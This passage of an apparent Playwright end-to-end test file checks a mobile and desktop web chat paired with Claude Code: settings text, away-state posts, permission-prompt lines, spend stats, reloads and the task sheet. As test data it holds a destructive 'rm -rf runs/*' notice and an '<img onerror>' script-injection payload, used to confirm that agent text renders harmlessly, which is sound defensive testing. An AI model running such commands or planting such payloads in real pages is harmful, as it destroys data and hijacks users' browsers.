    const got = await bubble.evaluate((b: HTMLElement) => ({ kids: [...b.children].map(c => c.tagName).join(), items: [...b.querySelectorAll('li')].map(l => l.textContent),
      dashes: [...b.querySelectorAll('p')].some(p => /(^|\n)- /.test(p.innerText)) }))
    if (got.kids !== 'P,UL,P' || got.items.join('|') !== 'config-loader waits|parser-fix failed' || got.dashes) throw new Error(JSON.stringify(got))
  })
  // the shell's views (#1284): a tap on the nav (the rail on a desktop), then the body shows it
  const goTo = async (name: string) => {
    await page.click(`#tabbar .tab[data-view="${name}"]`)
    await until(() => page.evaluate((n: string) => document.body.dataset.view === n, name))
  }
  await check('Settings holds what the gear\'s sheet did, as cards, and no way to answer Claude\'s prompts from here (#1350)', async () => {
    await goTo('stats')                                    // the gear's Savings went to Stats (#1284), Spend since #1618
    if ((await page.textContent('#spend')) !== 'No tasks have run this week.') throw new Error('a spend shown with no task')
    await goTo('settings')
    await until(async () => await page.locator('#settings').isVisible())
    if (!(await page.textContent('#settings')).includes('second lane')) throw new Error('no word on what this chat is')
    const heads = await page.$$eval('#settings .card h3', (h: Element[]) => h.map(x => x.textContent).join(' | '))
    // what the chat is, once: This chat went into How the chat works (the web app's review, 2026-11-26)
    if (heads !== 'How the chat works | While away | Notifications | Install the app | This device') throw new Error(heads)
    if (await page.locator('[data-away]').count()) throw new Error('"Let Claude go ahead" is back')
    const r = await fetch(base + 'api/prefs', { method: 'POST', headers: { Authorization: 'Bearer ' + token,
      'Content-Type': 'application/json' }, body: '{"away":"allow"}' })
    if (r.status !== 404) throw new Error(`/api/prefs answered ${r.status}`)
  })
  await check('the settings say you are away once you use this page after the terminal, and that prompts are answered in the terminal, a line here saying one waits (#959, #1350)', async () => {
    await goTo('settings')                                 // where the last check left it
    await until(async () => await page.locator('#settings').isVisible())
    const said = await page.textContent('#away-when')
    for (const want of ['use the chat on another device (open it or send a message here) after using the terminal',
                        'until you type or answer a prompt in the terminal again',
                        "Stats and Settings don't count, nor this page opened on the computer itself"])  // #1374
      if (!said.includes(want)) throw new Error(said)
    // the prompts said once, in How the chat works, not again under While away (the web app's review, 2026-11-26)
    if (await page.locator('#away-prompts').count() || said.includes('prompts')) throw new Error('While away says the prompts again')
    // its three lines, the story's words for the driver listening (#1355)
    const how = (await page.textContent('#how')).replace(/\s+/g, ' ')
    for (const want of ['This chat is a second lane to Claude', 'The terminal is where Claude lives',
                        'a prompt Claude raises (a permission, a question, a plan) is answered there, never here, and the line at the top of the chat says while one waits',
                        'more so with Claude run with permissions granted'])
      if (!how.includes(want)) throw new Error(how)
    // Settings' rule is its lead, above the section bar, said once (settings.lead took in rule.settings, 2026-12-04)
    const lead = (await page.textContent('#view-settings .set-lead')).replace(/\s+/g, ' ')
    if (!lead.startsWith('These are set by Claude') || !lead.includes('as it learns what you want. Change anything yourself whenever you like') || how.includes('source of truth'))
      throw new Error('lead: ' + lead)
    // #1720 (2026-12-03): the user's ask is the yes, Settings' rule never promises a second one
    if (/say yes/.test(how)) throw new Error('Settings still wait on a yes: ' + how)
    if ((how.match(/answered there|in the terminal/g) || []).length !== 1) throw new Error('said more than once: ' + how)
    await goTo('chat')
    await until(async () => await page.locator('#settings').isHidden())
  })
  await check('the page coming on screen in use tells the computer, and one hidden or unfocused does not (#959)', async () => {
    // #959: only a message sent here made the user away, so a phone picked up after the terminal
    // got none of the prompts. Using the page now counts; a background tab or one beside the terminal doesn't
    const at = () => existsSync(join(home, 'state/chat/page.json')) ? JSON.parse(readFileSync(join(home, 'state/chat/page.json'), 'utf8')).at : 0
    const show = (h: boolean) => page.evaluate((h: boolean) => {
      Object.defineProperty(document, 'hidden', { value: h, configurable: true })
      document.dispatchEvent(new Event('visibilitychange'))
    }, h)
    // What the page posts, counted from here, and none of its posts in flight before it starts
    // (the server writes page.json before it answers): page.json's time alone, read 1.5 s apart,
    // also moved for the last check's post landing during this one, and failed it on Chromium at
    // random (runs 47267962971 and 47338502469, 2026-12-04: the Chromium-only slow-state reload
    // refused the page's post, so the 30 s clock was off, and the back to Chat that ended the last
    // check posted again). A post is made in the event's own listener, fetch called before
    // post()'s first await, so the count is final once the event's evaluate returns: no sleep
    const posts = () => page.evaluate(() => window._activePosts)
    await until(async () => at() > 0 && await page.evaluate(() => window._activeOpen === 0))  // opened: in use
    const sw = join(home, 'state/chat/switch.json')
    const swWas = existsSync(sw) ? readFileSync(sw, 'utf8') : JSON.stringify({ on: true, v: 2 })
    writeFileSync(sw, JSON.stringify({ on: true, v: 2 }))
    try {
      let was = at()
      const sent = await posts()
      await page.evaluate(() => { document._hasFocus = document.hasFocus; document.hasFocus = () => false })
      await show(true); await show(false)                        // on screen, but the terminal has the focus
      await page.evaluate(() => dispatchEvent(new Event('focus')))
      if (await posts() !== sent || at() !== was) throw new Error('an unfocused page said it was in use')
      await page.evaluate(() => { document.hasFocus = document._hasFocus })
      await show(true); await show(false)                        // back on screen, in use
      if (await posts() !== sent + 1) throw new Error(`back on screen posted ${await posts() - sent} times`)
      await until(() => at() > was)
      // this page is the computer's own (its Host is localhost): in use, never away (#1374); a
      // phone's Host is another, the server's tests' (WebChat)
      const away = () => existsSync(join(home, 'state/chat/away.json')) ? JSON.parse(readFileSync(join(home, 'state/chat/away.json'), 'utf8')) : {}
      if (away().by === 'page') throw new Error('a localhost page made the user away: ' + JSON.stringify(away()))
      was = at()
      await show(true)
      await page.evaluate(() => { Object.defineProperty(document, 'hidden', { value: false, configurable: true }) })
      await page.evaluate(() => dispatchEvent(new Event('focus')))   // focused again
      if (await posts() !== sent + 2) throw new Error(`focused again posted ${await posts() - sent - 1} times`)
      await until(() => at() > was)
      was = at()
      await page.locator('.thread').click({ position: { x: 5, y: 5 } })  // a tap within 30 s of that: no more
      if (await posts() !== sent + 2 || at() !== was) throw new Error('reported again within 30 s')
    } finally {
      // as the checks before left it, on by default (#1281): left off, every listener the checks
      // after it write listens to nobody, as the chat off says now (#1537, 2026-11-26)
      writeFileSync(sw, swWas)
      // the document's own hidden again: left at false, the reload's own visibilitychange read
      // as visible and dialled the stream from a page being unloaded (a WebKit page error)
      await page.evaluate(() => { delete (document as any).hidden; if (document._hasFocus) document.hasFocus = document._hasFocus })
    }
  })
  await check('a failed activity post is not tried again on a timer, only on the next use (the #959 review)', async () => {
    // the #959 review: a page left in front on a phone put down retried every 5 s until the line
    // came back, after the user had typed in the terminal, and made them away with no use at all
    // a dead line, by the page's own fetch: WebKit routes no requests once the worker is registered
    await page.evaluate(() => {
      window._fetch = window.fetch; window._tries = 0
      window.fetch = (u, o) => String(u).includes('/api/active')
        ? (window._tries++, Promise.reject(new TypeError('Load failed'))) : window._fetch(u, o)
    })
    const tries = () => page.evaluate(() => window._tries)
    try {
      await sleep(31_000)                                        // past the last report's 30 s
      await page.locator('.thread').click({ position: { x: 5, y: 5 } })
      await until(async () => await tries() === 1)
      await sleep(6500)                                          // the old retry came at 5 s
      if (await tries() !== 1) throw new Error(`tried ${await tries()} times with no use`)
      await page.locator('.thread').click({ position: { x: 5, y: 5 } })  // used again: at once
      await until(async () => await tries() === 2)
    } finally {
      await page.evaluate(() => { window.fetch = window._fetch })
    }
  })
  await check('a click in Stats or Settings, or a tap on the nav leaving the chat, does not tell the computer the page is in use; back on Chat does (#1374)', async () => {
    // #1374: the web app is the desk's admin too, and a click in Settings made the user at the
    // terminal away, their next plan or question refused into the chat
    await page.evaluate(() => {
      window._fetch = window.fetch; window._active = []
      window.fetch = (u, o) => {
        if (String(u).includes('/api/active')) { window._active.push(document.body.dataset.view); return Promise.reject(new TypeError('Load failed')) }
        return window._fetch(u, o)
      }
    })
    const posted = () => page.evaluate(() => window._active)
    try {
      // each post refused, so none holds back the next for 30 s (ACTIVE_MS): the last check's wasn't either
      await goTo('settings')                                     // a tap on the nav, from the chat
      await page.locator('#view-settings').click({ position: { x: 5, y: 5 } })
      await page.keyboard.press('Shift')
      await goTo('stats')
      await page.locator('#view-stats').click({ position: { x: 5, y: 5 } })
      await page.evaluate(() => dispatchEvent(new Event('focus')))
      await sleep(1500)                                          // a claim that none was made
      if ((await posted()).length) throw new Error('posted from ' + (await posted()).join())
      await goTo('chat')                                         // the chat shown: in use
      await until(async () => { const p = await posted(); return p.length && p.every((v: string) => v === 'chat') })
    } finally {
      await page.evaluate(() => { window.fetch = window._fetch })
    }
  })
  await check('a prompt waiting in the terminal is the state line at the top, Copy its one button, no thread row and no answer card, and its settling clears it (#959, #1350, #1355)', async () => {
    // the wait is the listener's claim's, as the host writes it (#1481: another session's notice never is)
    const waits = (w?: object) => writeFileSync(join(home, 'state/chat/listener.json'),
      JSON.stringify({ session: 's1', cwd: '/home/u/project', pid: process.pid, busy: false, ...(w ? { waiting: w } : {}) }))
    const id = wb('chat', 'notice', '--tool', 'Bash', '--text', 'rm -rf runs/*').trim()
    if (id.startsWith('skipped')) throw new Error(id)
    waits({ kind: 'permission', tool: 'Bash', since: Date.now() / 1000, what: 'rm -rf runs/*' })
    const line = page.locator('#driver-state')
    await until(async () => (await line.isVisible()) && (await line.textContent()).includes('Claude is waiting for you in the terminal: a permission for Bash.'))
    if ((await line.locator('.dstate-what').textContent()) !== 'rm -rf runs/*') throw new Error(await line.textContent())
    if (!(await line.locator('.dstate-grant').textContent()).includes('claude --permission-mode auto')) throw new Error(await line.textContent())
    if ((await line.locator('button').count()) !== 1 || (await line.locator('button').textContent()) !== 'Copy') throw new Error('a button besides Copy')
    if ((await line.getAttribute('role')) !== 'status') throw new Error('not a status')
    // #1339: Copy is 44 px to tap, though the line is no taller: a tap 5 px over or under it lands on it
    const lands = await page.evaluate(() => { const b = document.querySelector('.dstate-copy')!, r = b.getBoundingClientRect()
      return [r.top - 5, r.bottom + 5].map(y => b.contains(document.elementFromPoint(r.left + r.width / 2, y))) })
    if (lands.join() !== 'true,true') throw new Error('Copy\'s hit area: ' + lands)
    if (!(await page.textContent('#presence-text')).includes('waiting for you in the terminal')) throw new Error(await page.textContent('#presence-text'))
    if (await page.locator('.row.notice').count()) throw new Error('a thread row for a wait')
    if (await page.locator('.row.ask, .card .choices').count()) throw new Error('an answer card on the page')
    // a message sent meanwhile waits behind the prompt
    await page.fill('#input', 'sent while it waits')
    await page.click('#send')
    await until(async () => (await page.locator('.row.user .meta').last().textContent()).includes('Waiting behind the prompt in the terminal'))
    const plan = wb('chat', 'notice', '--tool', 'ExitPlanMode', '--kind', 'plan').trim()
    if (!wb('chat', 'notice', '--done', id).startsWith('answered')) throw new Error('not settled')
    waits({ kind: 'plan', tool: 'ExitPlanMode', since: Date.now() / 1000 })
    // the oldest open prompt is the one named: now the plan's, which names no permissions
    await until(async () => (await line.textContent()).includes('a plan to approve'))
    if ((await line.textContent()).includes('permissions granted') || (await line.locator('button').count())) throw new Error('a plan names permissions')
    // settled there: the line clears
    if (!wb('chat', 'notice', '--done', plan).startsWith('answered')) throw new Error('not settled')
    waits()
    await until(async () => await line.isHidden())
    // #1720: the way out (permissions granted) is said on a device's first permission, never again
    waits({ kind: 'permission', tool: 'Bash', since: Date.now() / 1000, what: 'make deploy' })
    await until(async () => (await line.isVisible()) && (await line.textContent()).includes('make deploy'))
    if (await line.locator('.dstate-grant').count()) throw new Error('the grant said again: ' + await line.textContent())
    waits()
    await until(async () => await line.isHidden())
  })
  await check('Stats says what the week\'s tasks spent, Claude\'s tokens and the GPU\'s energy, and never a saving (#1618)', async () => {
    const usage = { turns: 2, calls: 5, input: 1000, cache_write_5m: 0, cache_write_1h: 10000, cache_read: 200000, output: 3000 }
    writeFileSync(join(home, 'state/results.jsonl'), JSON.stringify({ ts: Date.now() / 1000, outcome: 'accepted',
      claude: usage, diff: { files: 4, added: 61, removed: 1 }, gpu_wh: 600 }) + '\n')
    await page.reload()
    await goTo('stats')
    await until(async () => (await page.textContent('#spend')) === 'Claude Code used 56K tokens on the week\'s tasks. The GPU used 600 Wh.')
      .catch(async () => { throw new Error(await page.textContent('#spend')) })
    // #1618: no score, no badge, no saving against an estimate
    const shown = await page.textContent('#view-stats')
    if (/saved|save me|\/ 100|estimate/.test(shown)) throw new Error(shown)
    // #845: a price in the user's own currency showed as dollars on the phone
    writeFileSync(env.WB_SAVINGS, JSON.stringify({ kwh_price: 0.3 }))
    await page.reload()                                    // on #stats still: the hash is the view
    await goTo('stats')
    await until(async () => (await page.textContent('#spend')).includes('The GPU used 600 Wh, 0.18 at your electricity price.'))
    if ((await page.textContent('#spend')).includes('$')) throw new Error('a currency sign: ' + await page.textContent('#spend'))
    // #1022: an API task's dollars carry a `$` (OpenCode's unit): History's This week says them, once
    // (#1339: they counted trials, 3 tasks against History's 2), while the energy's cost has none (#845)
    const week = () => page.evaluate(() => [...document.querySelectorAll('#stats-body .st-row')]
      .filter(r => r.querySelector('dt')!.textContent === 'This week').map(r => r.querySelector('dd')!.textContent).join(''))
    appendFileSync(join(home, 'state/results.jsonl'), JSON.stringify({ ts: Date.now() / 1000, outcome: 'accepted', kind: 'api', provider: 'deepseek',
        model: 'deepseek/deepseek-flash', rounds: 1, api: { cost: 0.42, source: 'opencode' } }) + '\n')
    await page.reload()
    await goTo('stats')
    // one provider: no split, which said the total twice (#1339)
    await until(async () => /API spend ≈\$0\.42$/.test(await week())).catch(async () => { throw new Error(await week()) })
    // its model line: a mean of one round is `1 round`, never `1 rounds` (#1339)
    const lines = await page.evaluate(() => [...document.querySelectorAll('#stats-body .st-row dd')].map(d => d.textContent).join(' | '))
    if (!/1 task, 100% landed · a task averages 1 round\b/.test(lines) || /\b1 rounds\b/.test(lines)) throw new Error(lines)
    // #1135: at the catalog's prices a figure is an estimate (≈); at the user's own (wb model price) it isn't
    appendFileSync(join(home, 'state/results.jsonl'), JSON.stringify({ ts: Date.now() / 1000, outcome: 'accepted', kind: 'api', provider: 'deepinfra',
        model: 'deepinfra/acme-flash', api: { cost: 0.1, source: 'metered', prices: 'yours' } }) + '\n')
    await page.reload()
    await goTo('stats')
    await until(async () => /API spend ≈\$0\.52 \(.+ ≈\$0\.42, .+ \$0\.10\)$/.test(await week())).catch(async () => { throw new Error(await week()) })
    // the API task's Claude tokens join the card's (none recorded here), its dollars stay History's
    if ((await page.textContent('#spend')) !== 'Claude Code used 56K tokens on the week\'s tasks. The GPU used 600 Wh, 0.18 at your electricity price.') throw new Error(await page.textContent('#spend'))
    writeFileSync(env.WB_SAVINGS, '{}')  // no price again, for the next engine
    await goTo('chat')
    await until(async () => await page.locator('#spend').isHidden())
  })
  await check('the app: its worker runs, holds the key, and Settings says how to install it and get notifications', async () => {
    await goTo('settings')
    await until(() => page.evaluate(async () => !!(await navigator.serviceWorker.getRegistration())))
    await until(() => page.evaluate(async () => (await (await caches.open('wb-chat')).match('/key')) !== undefined))
    // the session's proof, never the token (#1707): the worker's fetch sends it beside the cookie
    const key = await page.evaluate(async () => [await (await (await caches.open('wb-chat')).match('/key'))!.text(), JSON.parse(localStorage.getItem('wb-chat-proof') || '""')])
    if (key[0] !== key[1] || key[0].includes(token)) throw new Error('the worker\'s key: not the proof')
    if (!(await page.textContent('#app')).includes('installs from the https address')) throw new Error('install offered over http')
    // its command as code, never its backticks as text (#1323), on the port this chat runs on: this
    // test's 13371, where the card said the default port whatever the port (#1562)
    const cmd = await page.$$eval('#app code', (c: Element[]) => c.map(x => x.textContent))
    if (JSON.stringify(cmd) !== JSON.stringify([`localhost:${PORT}`]) || (await page.textContent('#app')).includes('`'))
      throw new Error('the install card: ' + await page.textContent('#app'))
    const notify = await page.textContent('#notify')
    if (engine === 'webkit' ? !notify.includes('installed app') : !(await page.locator('#push').count())) throw new Error('notifications: ' + notify)
    await goTo('chat')
    await until(async () => await page.locator('#settings').isHidden())
  })
  await shell()
  if (desktop) return finish()   // the desktop: the shell and its views; the thread's checks are the phones'
  await check('what the page showed on screen is reported, so it is not pushed', async () => {
    await page.locator('.thread').click({ position: { x: 5, y: 5 } })  // in use: touched just now
    const shown = JSON.parse(readFileSync(join(home, 'state/chat/messages.jsonl'), 'utf8').trim().split('\n').filter(l => l.includes('"claude"')).at(-1)!).id
    await until(() => existsSync(join(home, 'state/chat/seen.jsonl')) && readFileSync(join(home, 'state/chat/seen.jsonl'), 'utf8').includes(shown))
  })
  await check("a page on screen but not in use doesn't stop the push, and reports it once it is used", async () => {
    // #537 (the 2026-11-20 audit): a desktop tab left visible silenced every device's pushes
    const seen = () => existsSync(join(home, 'state/chat/seen.jsonl')) ? readFileSync(join(home, 'state/chat/seen.jsonl'), 'utf8') : ''
    await page.evaluate(() => { document._hasFocus = document.hasFocus; document.hasFocus = () => false })
    wb('chat', 'reply', '--text', 'Nobody is at this tab.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('Nobody is at this tab.'))
    const id = messages().filter(m => m.text === 'Nobody is at this tab.').at(-1).id
    await sleep(1500)
    if (seen().includes(id)) throw new Error('an unfocused page reported it')
    await page.evaluate(() => { document.hasFocus = document._hasFocus })
    await page.locator('.thread').click({ position: { x: 5, y: 5 } })
    await until(() => seen().includes(id))
  })
  await check('a server that takes calls and never answers: the page heals itself once it is back, no reload', async () => {
    // the 2026-11-18 report: "Reconnecting" until a hard refresh
    await page.evaluate(() => { window.sameLoad = true })
    server.kill('SIGSTOP')  // accepts at the kernel, answers nothing: past the page's 40 s watchdog
    await page.fill('#input', 'sent while it hung')
    await page.click('#send')
    await sleep(46000)
    server.kill('SIGCONT')
    await until(() => messages().filter(m => m.text === 'sent while it hung').length === 1, 40000)
    wb('chat', 'reply', '--text', 'Healed.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes('Healed.'), 40000)
    await until(async () => await page.locator('#net').isHidden(), 20000)
    if (!(await page.evaluate(() => window.sameLoad))) throw new Error('the page reloaded')
    if (messages().filter(m => m.text === 'sent while it hung').length !== 1) throw new Error('landed twice')
  })
  await check('back on screen after the line died in its sleep: a new message shows at once, and on a push', async () => {
    // the owner, 2026-11-20: the push came at once, the open app showed the message 10 to 30 s
    // later. A proxy whose old connections go silent, as a phone's do after a sleep, new ones fine
    const socks = new Set<{ c: Socket; up: Socket; dead: boolean }>()
    const proxy = createServer(c => {
      const up = dial(PORT, '127.0.0.1'), s = { c, up, dead: false }
      socks.add(s)
      c.on('data', d => { if (!s.dead) up.write(d) })
      up.on('data', d => { if (!s.dead) c.write(d) })
      for (const x of [c, up]) x.on('error', () => {}).on('close', () => { c.destroy(); up.destroy(); socks.delete(s) })
    })
    await new Promise<void>(r => proxy.listen(PORT + 7, '127.0.0.1', r))
    const p = await ctx.newPage()
    p.on('pageerror', onError)
    const hide = (h: boolean) => p.evaluate((h: boolean) => {
      Object.defineProperty(document, 'hidden', { value: h, configurable: true })
      document.dispatchEvent(new Event('visibilitychange'))
    }, h)
    try {
      await p.goto(`http://localhost:${PORT + 7}/#token=${token}`)
      await until(async () => (await p.textContent('#presence-text')).includes('listening'))
      for (const [n, wake] of [[1, () => hide(false)] as const,
                               [2, () => p.evaluate(() => navigator.serviceWorker.dispatchEvent(
                                 new MessageEvent('message', { data: { kind: 'push' } })))] as const]) {
        for (const s of socks) s.dead = true                 // the sleep: the line goes silent
        if (n === 1) await hide(true)
        await sleep(n === 1 ? 4000 : 1000)
        wb('chat', 'reply', '--text', `While you slept ${n}.`)
        await sleep(500)
        await wake()
        await until(async () => (await p.locator('.row.claude .bubble').last().textContent()).includes(`While you slept ${n}.`), 5000)
      }
    } finally {
      await p.close()
      for (const s of socks) { s.c.destroy(); s.up.destroy() }
      proxy.close()
    }
  })
  await check('an updated page reloads itself once per build, keyed, with the thread and the draft, a second update inside the gap waited out (2026-12-04)', async () => {
    // the owner, 2026-12-04: "nobody should ever have to manually hit refresh, for any reason". A
    // second build inside the once-a-minute limit was dropped, and the page stayed on the first
    const css = join(ROOT, 'workbench/chat_static/app.css'), was = statSync(css)
    const served = /<meta name="wb-build" content="([0-9a-f]+)">/.exec(await (await fetch(base)).text())
    if (!served) throw new Error('index.html carries no wb-build meta')
    let loads = 0
    const loaded = () => { loads++ }
    const box = async () => {
      if ((await page.inputValue('#input')) !== 'half a thought') throw new Error('the draft: ' + JSON.stringify(await page.inputValue('#input')))
    }
    const update = async (at: Date, said: string) => {
      await page.evaluate(() => { window.sameLoad = true })
      utimesSync(css, was.atime, at)
      wb('chat', 'reply', '--text', said)  // any change sends the new build
      await until(async () => !(await page.evaluate(() => window.sameLoad)), 30000)
      await until(async () => (await page.locator('.row.claude .bubble').last().textContent()).includes(said))
    }
    await page.fill('#input', 'half a thought')
    page.on('load', loaded)
    try {
      await update(new Date(), 'After the update.')
      await box()
      await update(new Date(Date.now() + 5000), 'After the second update.')  // inside RELOAD_GAP_MS
      await sleep(2000)
      if (loads !== 2) throw new Error(`${loads} loads for two builds`)
      await box()
    } finally {
      utimesSync(css, was.atime, was.mtime)
      await update(was.mtime, 'Back as it was.')  // and its reload, before the next check
      page.off('load', loaded)
      await page.fill('#input', '')
    }
  })
  await check('a page served with older files than its first state\'s build reloads itself once: its build is index.html\'s wb-build meta (2026-12-04)', async () => {
    // it took the first state's build as its own, so files changed between its load and that state
    // left it on the old page (the review of 2026-12-04: the meta was checked, never read)
    const c: any = await browser.newContext({ ...ctxFor(device), serviceWorkers: 'block' })
    try {
      const p = await c.newPage()
      p.on('pageerror', onError)
      let loads = 0, meta = true
      p.on('load', () => { loads++ })
      await c.route(base, async (r: any) => {  // index.html as the older files' build served it
        const a = await r.fetch()
        const body = (await a.text()).replace(/(<meta name="wb-build" content=")[0-9a-f]+/, '$1older')
        if (!body.includes('content="older"')) meta = false
        await r.fulfill({ response: a, body })
      })
      await p.goto(base + '#token=' + token)
      await until(async () => !meta || loads >= 2, 20000)
      if (!meta) throw new Error('index.html carries no wb-build meta')
      await until(async () => await p.locator('#input').isVisible())
      await sleep(2000)
      if (loads !== 2) throw new Error(`${loads} loads, not the one reload`)
    } finally { await c.close() }
  })
  await check('the strip over the thread names each open task\'s model, GPU or API, by the web app\'s one name for it (#1016, #1339)', async () => {
    const t = join(home, 'state/tasks/fix-auth')
    mkdirSync(t, { recursive: true })
    writeFileSync(join(t, 'task.json'), JSON.stringify({ name: 'fix-auth', model: 'deepseek/deepseek-flash', via: 'api',
      provider_name: 'DeepSeek', created_at: Date.now() / 1000 }))
    writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'running', round: 1, updated_at: Date.now() / 1000 }))
    try {
      wb('chat', 'reply', '--text', 'Started fix-auth.')  // a chat change wakes the stream
      // #1339: no catalog here names it, so the id's last part; the provider is the sheet's note
      // a phone's strip is one line of counts and names, the model left to the sheet (#1339)
      await until(async () => (await page.textContent('#tasks')) === (desktop ? 'Running: fix-auth · API · deepseek-flash' : '1 running: fix-auth'))
      if (await page.locator('#tasks').isHidden()) throw new Error('the strip is hidden')
      const width = await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)
      if (!width) throw new Error('the page scrolls sideways')
    } finally { rmSync(t, { recursive: true, force: true }) }
    wb('chat', 'reply', '--text', 'Done with fix-auth.')
    await until(async () => await page.locator('#tasks').isHidden())
  })
  await check('a backlog on the strip names three, counts the queued apart and leaves the thread the screen (#1097)', async () => {
    // 25 open tasks were 22 lines of "Running: …" on an iPhone, the queued read as running, and
    // the thread a 36 px sliver; a task wb stop --all parked stays off it (chat.open_tasks); one
    // asking waits on Claude, never counted running (the #1097 review)
    const made: string[] = []
    const task = (name: string, phase: string, i: number, status = {}) => {
      const t = join(home, 'state/tasks', name)
      mkdirSync(t, { recursive: true }); made.push(t)
      writeFileSync(join(t, 'task.json'), JSON.stringify({ name, created_at: Date.now() / 1000 + i,
        ...(i % 2 ? { model: 'deepinfra/deepseek-ai/DeepSeek-V4.1-Flash', via: 'api', provider_name: 'DeepInfra' }
          : { model: 'qwen3-coder-30b' }) }))
      writeFileSync(join(t, 'status.json'), JSON.stringify({ phase, round: 1, updated_at: Date.now() / 1000, ...status }))
    }
    for (let i = 0; i < 25; i++) task(`backlog-step-${String(i).padStart(2, '0')}`, i < 3 ? 'queued' : i < 5 ? 'running' : i === 5 ? 'asking' : 'queued', i)
    task('old-parked', 'review', -1, { parked: Date.now() / 1000 })
    try {
      wb('chat', 'reply', '--text', 'Started the backlog.')
      if (desktop) {
        await until(async () => (await page.textContent('#tasks')).startsWith('2 running, 1 waiting on Claude, 22 queued: backlog-step-03 · '))
        const text = await page.textContent('#tasks')
        if (!text.endsWith('; +22 more') || text.includes('old-parked') || !text.includes('; backlog-step-05 (asking) · '))
          throw new Error('the strip says: ' + text)
      } else await until(async () => (await page.textContent('#tasks')) === '2 running, 1 needs Claude, 22 queued: backlog-step-03, backlog-step-04, backlog-step-05 +22')
      const got = await page.evaluate(() => ({ strip: document.getElementById('tasks')!.getBoundingClientRect().height,
        thread: document.getElementById('scroll')!.getBoundingClientRect().height, height: innerHeight, line: parseFloat(getComputedStyle(document.getElementById('tasks')!).lineHeight) || 18 }))
      if (got.strip > got.line * (desktop ? 3 : 1) + 16) throw new Error(`the strip is ${got.strip} px tall`)
      if (got.thread < got.height * 0.4) throw new Error(`the thread has ${got.thread} of ${got.height} px`)
    } finally { for (const t of made) rmSync(t, { recursive: true, force: true }) }
    wb('chat', 'reply', '--text', 'Backlog done.')
    await until(async () => await page.locator('#tasks').isHidden())
  })
  await check('a tap on the strip opens the task sheet: summary, diff and log as text, and a reply tagged with the task (#1201)', async () => {
    // the report, diff and log are agent-written: drawn as text, never markup, on a page that
    // answers Claude Code's dialogs
    const repo = join(home, 'sheet-repo'), t = join(home, 'state/tasks/fix-sheet')
    const git = (...a: string[]) => execFileSync('git', ['-C', repo, '-c', 'user.email=t@t', '-c', 'user.name=t', ...a], { encoding: 'utf8' })
    mkdirSync(repo, { recursive: true }); git('init', '-q', '-b', 'main')
    writeFileSync(join(repo, 'README.md'), 'hello\n'); git('add', '.'); git('commit', '-qm', 'init')
    const base = git('rev-parse', 'HEAD').trim()
    mkdirSync(t, { recursive: true }); git('worktree', 'add', '-q', '-b', 'wb/fix-sheet', join(t, 'worktree'), base)
    writeFileSync(join(t, 'worktree/README.md'), 'hello\nworld <img src=x onerror="window.pwned=1">\n')
    writeFileSync(join(t, 'task.json'), JSON.stringify({ name: 'fix-sheet', model: 'qwen3-coder-30b', model_label: 'Qwen3 Coder 30B', repo, base,
      branch: 'wb/fix-sheet', created_at: Date.now() / 1000 - 300 }))
    writeFileSync(join(t, 'status.json'), JSON.stringify({ phase: 'review', round: 1, last: 'tests pass', updated_at: Date.now() / 1000 - 60 }))
    mkdirSync(join(t, 'rounds/1'), { recursive: true })
    writeFileSync(join(t, 'rounds/1/summary.md'), 'Changed the README. <b id="bold">not bold</b>\n')
    // more rows than the Log's box holds, the worktree's path in each (#1339: written away, and
    // the Log opens at its newest row)
    writeFileSync(join(t, 'events.jsonl'), Array.from({ length: 40 }, (_, i) => JSON.stringify({ kind: 'tool', round: 1, tool: 'read',
      brief: join(t, 'worktree', `src/f${i}.py`), ok: true, ts: Date.now() / 1000 }) + '\n').join('')
      + JSON.stringify({ kind: 'tool', round: 1, tool: 'bash', brief: 'pytest -q', ok: true, ts: Date.now() / 1000 }) + '\n')
    try {
      wb('chat', 'reply', '--text', 'Started fix-sheet.')
      await until(async () => (await page.textContent('#tasks')).includes('fix-sheet'))
      await page.click('#tasks')
      await until(async () => await page.locator('#task-sheet').isVisible())
      // #1561: the focus stays where the user is: Back after opening a row, the row on coming
      // back, the strip on Escape from inside the sheet; it fell to <body> each time
      const focus = () => page.evaluate(() => { const a = document.activeElement as HTMLElement; return a.id || a.dataset.task || a.tagName })
      await page.focus('.ts-row:has-text("fix-sheet")'); await page.keyboard.press('Enter')
      await until(async () => (await focus()) === 'ts-back').catch(async () => { throw new Error('the focus is on ' + await focus()) })
      await page.keyboard.press('Enter')
      await until(async () => (await focus()) === 'fix-sheet').catch(async () => { throw new Error('the focus is on ' + await focus()) })
      await page.keyboard.press('Escape')
      await until(async () => (await focus()) === 'tasks' && await page.locator('#task-sheet').isHidden())
      await page.keyboard.press('Enter')
      await until(async () => await page.locator('#task-sheet').isVisible())
      await page.click('.ts-row:has-text("fix-sheet")')
      await until(async () => (await page.textContent('#ts-body')).includes('Changed the README. <b id="bold">not bold</b>'))
      if (await page.locator('#bold').count()) throw new Error('the report was drawn as markup')
      if (desktop) {
        // #1554: from 1100 px the sheet is a column beside the chat, the thread and the box not under
        // it, and a tap in the chat leaves it open
        const g = await page.evaluate(() => { const r = (q: string) => document.querySelector(q)!.getBoundingClientRect().toJSON()
          return { sheet: r('#task-sheet'), thread: r('#thread'), composer: r('#composer'), view: r('#view-chat') } })
        const near = (a: number, b: number) => Math.abs(a - b) <= 2
        if (g.sheet.left < g.thread.right - 1 || g.sheet.left < g.composer.right - 1 || !near(g.sheet.right, g.view.right)
            || !near(g.sheet.top, g.view.top) || !near(g.sheet.bottom, g.view.bottom)) throw new Error('not docked: ' + JSON.stringify(g))
        await page.click('#input')
        await sleep(300)  // a claim that the tap closes nothing
        if (await page.locator('#task-sheet').isHidden()) throw new Error('a tap in the chat closed the docked sheet')
      }
      const sum = await page.textContent('#ts-body')
      if (!sum.includes('review · round 1 · GPU Qwen3 Coder 30B') || !sum.includes('tests pass') || !sum.includes('started 5m ago'))
        throw new Error('the summary says: ' + sum)
      await page.click('#ts-tabs [data-part="diff"]')
      await until(async () => (await page.textContent('#ts-body')).includes('README.md | 1 +'))
      await page.focus('text=Show the whole diff'); await page.keyboard.press('Enter')
      await until(async () => (await page.locator('.ts-diff .add').count()) > 0)
      if ((await focus()) === 'BODY') throw new Error('the whole diff took the focus to <body>')  // #1561
      if (!(await page.textContent('.ts-diff')).includes('+world <img src=x onerror="window.pwned=1">')) throw new Error(await page.textContent('.ts-diff'))
      await page.click('#ts-tabs [data-part="log"]')
